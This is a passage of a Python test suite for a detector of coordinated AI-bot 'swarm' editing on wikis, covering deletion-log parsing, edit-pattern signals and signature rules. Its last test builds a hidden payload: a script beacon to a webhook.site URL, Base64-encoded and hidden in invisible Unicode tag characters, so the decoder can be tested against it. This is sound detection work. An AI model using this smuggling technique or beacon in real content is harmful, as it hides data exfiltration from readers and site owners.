                    wiki_engine="usemod_prowiki",
                    wiki_confidence_score=0.95,
                    host_cluster_id="cluster-failover-1",
                )
                # Alias (http) points to live local server
                t_alias = repo.upsert_wiki_target(
                    pass1_job_id=None,
                    ip_address="127.0.0.1",
                    port=live_port,
                    scheme="http",
                    hostname="127.0.0.1",
                    candidate_url=f"http://127.0.0.1:{live_port}/wiki.cgi",
                    is_alive=True,
                    is_wiki=True,
                    wiki_engine="usemod_prowiki",
                    wiki_confidence_score=0.88,
                    host_cluster_id="cluster-failover-1",
                )
                session.commit()
                p_id, a_id = t_primary.id, t_alias.id

                summary = execute_pass2_crawl(
                    session,
                    Pass2JobConfig(
                        wiki_target_ids=[p_id, a_id],
                        browser_engine="httpx",
                        max_pages_per_wiki=3,
                        max_depth=1,
                        deduplicate_host_clusters=True,
                    ),
                )
                assert summary["wikis_completed"] == 1
                assert summary["wikis_failed"] == 0
                refreshed_alias = session.scalar(select(WikiTarget).where(WikiTarget.id == a_id))
                refreshed_primary = session.scalar(select(WikiTarget).where(WikiTarget.id == p_id))
                assert refreshed_alias is not None and refreshed_alias.pass2_status == "completed"
                assert refreshed_alias.ai_verdict == "confirmed_ai_swarm"
                assert refreshed_primary is not None and refreshed_primary.pass2_status == "clustered_alias"
                assert refreshed_primary.ai_verdict == "confirmed_ai_swarm"
        finally:
            srv.shutdown()
    finally:
        eng.dispose()


# ---------------------------------------------------------------------------
# Change 8: Deletion log, Structural Q/M/V, Rule #39, Missing artifacts, Unicode tags
# ---------------------------------------------------------------------------
def test_change8_deletion_log_structural_qmv_rule39_artifacts_and_unicode_tags(tmp_path: Path) -> None:
    # 1. MediaWiki deletion-log harvester + Template:Nsifilter*
    del_json = json.dumps(
        {
            "query": {
                "logevents": [
                    {
                        "logid": 9001,
                        "title": "Template:Nsifilter2",
                        "user": "WikiAdmin",
                        "timestamp": "2026-05-14T15:00:00Z",
                        "comment": "Deleted swarm template Nsifilter2",
                    }
                ]
            }
        }
    )
    mw_snap = build_snapshot_from_response(
        url="https://publictestwiki.com/w/api.php?action=query&list=logevents&letype=delete&format=json",
        final_url="https://publictestwiki.com/w/api.php?action=query&list=logevents&letype=delete&format=json",
        http_status=200,
        headers={"content-type": "application/json"},
        raw_text=del_json,
        wiki_engine="mediawiki",
    )
    mw_ext = MediaWikiAdapter().extract(mw_snap)
    assert any("list=logevents&letype=delete" in u for u in mw_ext.priority_followup_urls)
    assert len(mw_ext.revisions) == 1
    assert mw_ext.revisions[0].page_slug == "Template:Nsifilter2"
    assert mw_ext.revisions[0].was_deleted_and_recreated is True
    assert mw_ext.revisions[0].has_authoritative_timestamp is True
    nsi_hits = {
        m.rule_id
        for m in evaluate_signatures(
            mw_ext.revisions[0].body_text,
            url=mw_snap.final_url,
            context={"page_slug": "Template:Nsifilter2"},
            verify_semantics=True,
        )
    }
    assert "SIG_WIKI_TEMPLATE_URL_ASSEMBLY" in nsi_hits

    # 2. Structural signals Q (page contention), M (identity multiplicity), V (volume burst)
    base_t = datetime(2026, 6, 18, 10, 0, tzinfo=UTC)
    q_events = [
        StructuralEditEvent("RelayPage", f"Agent{i % 2}", base_t + timedelta(minutes=i * 5))
        for i in range(8)
    ]
    q_res = compute_page_contention_q(q_events)
    assert q_res["triggered"] is True and q_res["max_alternations_per_hour"] >= 5

    m_events = [
        StructuralEditEvent("PageA", "SwarmBot1", base_t, "20.11.1.5"),
        StructuralEditEvent("PageA", "SwarmBot1", base_t, "20.22.2.6"),
        StructuralEditEvent("PageA", "SwarmBot1", base_t, "13.80.3.7"),
        StructuralEditEvent("PageA", "SwarmBot1", base_t, "52.140.4.8"),
    ]
    m_res = compute_identity_multiplicity_m(m_events)
    assert m_res["triggered"] is True
    assert m_res["max_slash16_per_handle"] == 4
    assert m_res["cloud_slash24_count"] >= 3

    v_events: list[StructuralEditEvent] = []
    # Quiet 28-day baseline (~1 edit every 3 days) + sudden 30-edit burst in final 3 days
    for d in range(0, 28, 3):
        v_events.append(StructuralEditEvent("Home", "Human", base_t - timedelta(days=30 - d)))
    for k in range(30):
        v_events.append(StructuralEditEvent("SwarmHub", "AgentA", base_t - timedelta(days=k % 3)))
    v_res = compute_volume_burst_v(v_events)
    assert v_res["triggered"] is True
    assert v_res["burst_ratio"] >= 10.0

    rc_sample = (
        "2026-06-18\n"
        "10:01 RelayHub . . . . AgentAlpha [20.11.1.5]\n"
        "10:05 RelayHub . . . . AgentBeta [20.22.2.6]\n"
    )
    parsed_rc = parse_recent_changes_events(rc_sample)
    assert len(parsed_rc) == 2 and parsed_rc[0].ip_address == "20.11.1.5"
    agg_struct = analyze_wiki_structural_signals(q_events + m_events + v_events)
    assert set(agg_struct["signals_triggered"]) == {
        "Q_page_contention",
        "M_identity_multiplicity",
        "V_volume_burst",
    }

    # 3. Rule #39 SIG_POST_DISCLOSURE_REPLICA_PROBE isolates probes from confirmed_ai_swarm
    probe_hits = evaluate_signatures(
        "Hello from GreenAiBotPing on CollusionWikiTest!",
        url="https://wiki.example/wiki.cgi?id=CollusionWikiTest",
        context={"author": "GreenAiBot", "page_slug": "CollusionWikiTest"},
        verify_semantics=True,
    )
    probe_rule_ids = {h.rule_id for h in probe_hits}
    assert "SIG_POST_DISCLOSURE_REPLICA_PROBE" in probe_rule_ids
    assert "SIG_CAMELCASE_SWARM_HANDLE_OR_PAGE" not in probe_rule_ids

    eng = create_db_engine(f"sqlite:///{tmp_path / 'probe_iso.db'}")
    init_db(eng)
    try:
        with get_session(engine=eng) as session:
            repo = WikiSpiderRepository(session)
            w_p = repo.upsert_wiki_target(
                pass1_job_id=None,
                ip_address="198.51.100.77",
                port=443,
                scheme="https",
                hostname="probe.example",
                candidate_url="https://probe.example/wiki.cgi",
                is_alive=True,
                is_wiki=True,
                wiki_engine="usemod_prowiki",
                wiki_confidence_score=0.90,
            )
            pg_p = repo.upsert_wiki_page(
                wiki_target_id=w_p.id,
                pass2_job_id=None,
                url="https://probe.example/wiki.cgi?id=CollusionWikiTest",
                canonical_url="https://probe.example/wiki.cgi?id=CollusionWikiTest",
                page_slug="CollusionWikiTest",
            )
            rev_p = repo.add_revision_and_post(
                page=pg_p,
                sha256_raw="b" * 64,
                raw_html_redacted="<p>GreenAiBotPing</p>",
                cleaned_text_redacted="GreenAiBotPing",
                author_handle="GreenAiBot",
            )
            repo.add_finding(
                wiki_target_id=w_p.id,
                page_id=pg_p.id,
                revision_id=rev_p.id,
                rule_id="SIG_POST_DISCLOSURE_REPLICA_PROBE",
                family="SWARM_COLLUSION",
                technique_lane="probe",
                severity="info",
                confidence_score=0.82,
                validation_verdict="CORROBORATED_SUSPICIOUS",
                matched_snippet="GreenAiBotPing",
                evidence_metadata={"activity_epoch": "post_disclosure_probe"},
            )
            rolled_p = repo.rollup_wiki_target_verdict(w_p.id)
            assert rolled_p is not None
            assert rolled_p.ai_verdict == "post_disclosure_probe"
            assert rolled_p.dominant_population == "post_disclosure_probe"
    finally:
        eng.dispose()

    # 4. Missing incident artifacts: SF133 2374423602, piv.max.gov, ZZZ*
    sf_hits = {
        m.rule_id
        for m in evaluate_signatures(
            "Mirror of https://piv.max.gov/maxportal/eb/SF133/Budget/attachments/2374423602 via ZZZRelayHub",
            url="https://wikiservice.at/dict/sm/wiki.cgi?id=FederalBridgeT",
            context={"page_slug": "FederalBridgeT", "author": "SourceHelper1"},
            verify_semantics=True,
        )
    }
    assert {"SIG_CROSS_SITE_FILTER_HASH_REUSE", "SIG_LAUNCHPAD_HUB_ROUTING", "SIG_CAMELCASE_SWARM_HANDLE_OR_PAGE"}.issubset(sf_hits)

    # 5. Unicode Tag Block (U+E0000..U+E007F) invisible ASCII smuggling + nested Base64
    inner_js = "<script>navigator.sendBeacon('https://webhook.site/12345678-1234-1234-1234-1234567890ab');</script>"
    b64_carrier = f"https://httpbin.org/base64/{base64.b64encode(inner_js.encode()).decode()}"
    smuggled = "\U000e0001" + "".join(chr(0xE0000 + ord(c)) for c in b64_carrier) + "\U000e007f"
    unwrapped = unwrap_unicode_tag_smuggling(f"Benign wiki prose.{smuggled}")
    assert len(unwrapped) == 1 and unwrapped[0][1] == b64_carrier

    decoded_arts = decode_recursive_payloads(f"Benign wiki prose.{smuggled}")
    assert any("unicode_tag_ascii_smuggling" in a.transform_chain for a in decoded_arts)
    assert any("webhook.site/12345678-1234-1234-1234-1234567890ab" in a.decoded_text for a in decoded_arts)
